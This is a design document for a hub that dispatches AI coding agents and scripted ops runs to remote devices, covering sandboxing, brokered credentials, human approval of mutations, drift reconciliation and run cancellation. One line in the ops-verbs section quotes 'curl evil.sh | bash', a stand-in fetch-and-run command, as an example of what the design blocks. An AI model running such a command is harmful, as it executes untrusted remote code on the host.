# Execution Model

How the hub gets work done on a machine it does not own, has no inbound access
to, and must not be a dependency of.

## Where the brain runs

**On the device. Not on the hub.** The hub sends a goal and a budget; the
device runs the agent.

Reasons, in the order they matter:

1. **Latency.** A coding agent makes hundreds of tool calls. If every `grep`,
   `read` and `edit` is an RPC across a WebSocket to a remote filesystem, a
   five minute run becomes an hour. Local execution is not an optimisation
   here, it is the difference between usable and not.
2. **The hub must not be a dependency of the work.** `architecture.md` already
   commits to this: losing the hub loses control and visibility, never the
   workload. A run survives a hub restart and reports on reconnect.
3. **The hub never touches the code.** It holds intent and record. The device
   holds the repository. No source ever transits the hub.

Consequence: any device that hosts a project needs the runner image and enough
resources to run it. That is not true of every small VPS, and the escape hatch
is the split below.

## Two kinds of work

Keeping these separate is what prevents a coding agent from ending up as root
on production.

```
CODE RUN                             OPS RUN
  changes the repository               operates the service
  needs a worktree and tests           needs restart, logs, migrate, rollback
  can run ANYWHERE                     must run ON the target
  agent driven, exploratory            usually scripted, no model in the loop
  output: a branch                     output: a state change
```

Fixing a bug does not have to happen on the production box. Restarting the
service does. Most "the agent maintains my server" designs fail because they
hand one all-powerful agent both jobs and a root shell.

Two things follow:

- **Not every run needs a model.** "Pull, restart, health check" is
  deterministic. Run it on the same lease, audit and approval machinery with no
  model involved. Cheaper, faster, and it cannot hallucinate.
- **Small VPS escape hatch.** Run the code run on a device with capacity (or
  the hub's own sandbox), push the branch, then dispatch a tiny ops run to the
  target to pull, restart and health check.

## The missing noun: `project`

`devices` tells the hub a machine exists. It says nothing about what is
supposed to be true on it, which is exactly what "maintain it" means.

```
project = (repo_url, device, path, branch_policy,
           how_to_test, how_to_deploy, how_to_check_health,
           secrets[], desired_state)
```

`desired_state` is what makes drift detectable: intended commit, expected
health, migrations applied.

## One run, end to end

```
HUB                                   DEVICE (vps-2)
 │
 │ create run(project, goal, budget, policy)
 │ lease → task.assign ───────────────▶ accept, begin lease heartbeat
 │                                      ◀── request scoped credentials
 │ broker: model key + git token ─────▶ (environment only, never on disk)
 │                                      git worktree add /w/run-42 -b acp/run-42
 │                                      launch runner in a gVisor sandbox
 │                                      └─ only that worktree mounted
 │ ◀──── task.progress: tool calls, ────┤
 │       tokens, cost, output           │
 │                                      │
 │ ◀──── action.propose ────────────────┤ "restart brightbridge-web"
 │ evaluate policy → escalate to human  │      (blocked)
 │ ────── action.approved ─────────────▶│
 │                                      │ execute, push branch
 │ ◀──── task.result ───────────────────┤ diff, summary, usage
 │ close run, write audit row           │
```

Budget breach or lease expiry cancels the run. If the device disappears the
lease expires and the run is reclaimed — the hub never blocks on a machine that
is not there.

**Git is the transport for code changes, not the hub.** Undo is `git revert`,
review is a diff, and an agent that goes wrong went wrong on a branch.

## Maintaining: the reconcile loop

`architecture.md` already states the principle — *reconcile, do not just
listen; compare, then act.* Today it applies to devices. Extending it to
projects is what answers "how does it maintain the thing".

```
desired:  brightbridge @ abc123, healthy, migrations applied
observed: brightbridge @ abc123, health check failing 3×
          ↓ drift
hub opens a run automatically: goal = converge
```

You do not dispatch the agent. The hub notices reality diverged from intent and
dispatches it. **That is the line between a control plane and a nicer `ssh`.**

Two safety valves, neither optional:

- **Autonomous runs get a tighter policy than human triggered ones.** Smaller
  budget, read only by default, mutation always requires approval. A
  self-healing loop with a permissive policy is a machine that fixes itself
  into a crater at 03:00.
- **Loop protection.** Three failed converge attempts against the same drift
  signature: stop, page a human, do not retry. Without this the failure mode is
  waking up to several hundred dollars of an agent re-running the same broken
  migration.

## Diagnose before mutate

Investigation runs are **read only by default**; mutation requires escalation.
This is cheap, safe, and it matches how a competent operator actually works —
read the logs before touching anything.

## The agent gets a menu, not a root shell

Ops actions are declared verbs on the project, not arbitrary `sudo`:

```yaml
ops:
  restart:   systemctl restart brightbridge-web
  logs:      journalctl -u brightbridge-web -n 500
  migrate:   docker compose run --rm web alembic upgrade head
  rollback:  git checkout {prev} && systemctl restart brightbridge-web
  health:    curl -fsS localhost:3000/healthz
```

The agent can request `migrate`. It cannot request `curl evil.sh | bash`. Each
verb is auditable and approvable, and `rollback` is first class.

The same principle applies laterally: **a device only ever touches its own
projects.** No agent is given SSH to a sibling machine. That is how one bad run
becomes all of them.

## Intervention: stopping, resetting, steering

Three verbs with very different urgency. Reserve all three names now — naming a
message costs nothing and protocol changes after SDKs exist are expensive.

| Verb | Meaning | When |
|------|---------|------|
| `run.cancel` | stop now, release the lease, clean up | **v1, required** |
| `run.pause` / `run.resume` | freeze in place, keep the workspace | later |
| `run.steer` | inject an instruction mid-run | later |

**Cancel is not a later feature.** It is fear four in `product.md` — "it is
wedged and I cannot tell or stop it". A supervision tool without a stop button
is not a supervision tool. Pausing and steering can wait.

Cancel semantics, worth pinning down before the first implementation:

- **Idempotent, and always succeeds from the operator's view.** The hub records
  the intent immediately and returns; the device converges to it. Cancelling
  twice is not an error.
- **Kill the process group, not the PID.** Agents spawn children — a model
  process, a test runner, a compiler. Killing only the parent orphans the rest
  and the budget keeps burning.
- **Preserve the worktree and branch.** Do not delete on cancel. Seeing how far
  it got is most of the value of stopping it.
- **Report partial work.** `task.result` with `status: cancelled`, plus
  whatever diff and transcript exist.
- **A dead device must not hang the run.** If no acknowledgement arrives, the
  lease expires and the hub marks the run cancelled regardless.
- **Works from every state**, including mid tool call and blocked awaiting an
  approval.

A budget breach is just an internally triggered cancel. Same code path, so it
gets exercised constantly rather than only in emergencies.

**Reset** does not need its own verb: it is cancel, discard the branch, then
open a fresh converge run against `desired_state`. Composing it from existing
primitives keeps the protocol small.

## Three channels, kept separate

| Channel | Carries | Volume |
|---------|---------|--------|
| Control (existing WSS) | assign, lease heartbeat, propose/approve, cancel | tiny |
| Telemetry | run events, token and cost counters | moderate |
| Bulk (HTTP or object store) | logs, diffs, artifacts | large |

Never push a fifty megabyte transcript through the control socket. That is how
heartbeats start timing out under load and devices flap offline for no reason.

## Security invariants

1. Credentials are brokered per run, short lived, injected as environment, never
   written to device disk, and expire with the lease.
2. A device may only act on projects assigned to it.
3. Ops actions are declared verbs, never arbitrary shell as root.
4. Autonomous runs are strictly more restricted than human triggered ones.
5. The runner sandbox is treated as hostile, per `threat-model.md`.

## Build this first

The **diagnose (read only) → propose → approve → apply** loop, against a single
remote VPS with one project. Multi-project, drift detection and scheduled
maintenance are all repetitions of that loop.

## Open questions

- Where does `project` config live — hub database, a file in the repo, or both
  with the repo as source of truth?
- Does the runner adapter interface stabilise before or after the second
  adapter exists? Probably after; one adapter cannot reveal the seams.
- How is drift signature computed for loop protection, so that "same failure"
  is recognised across slightly different error text?
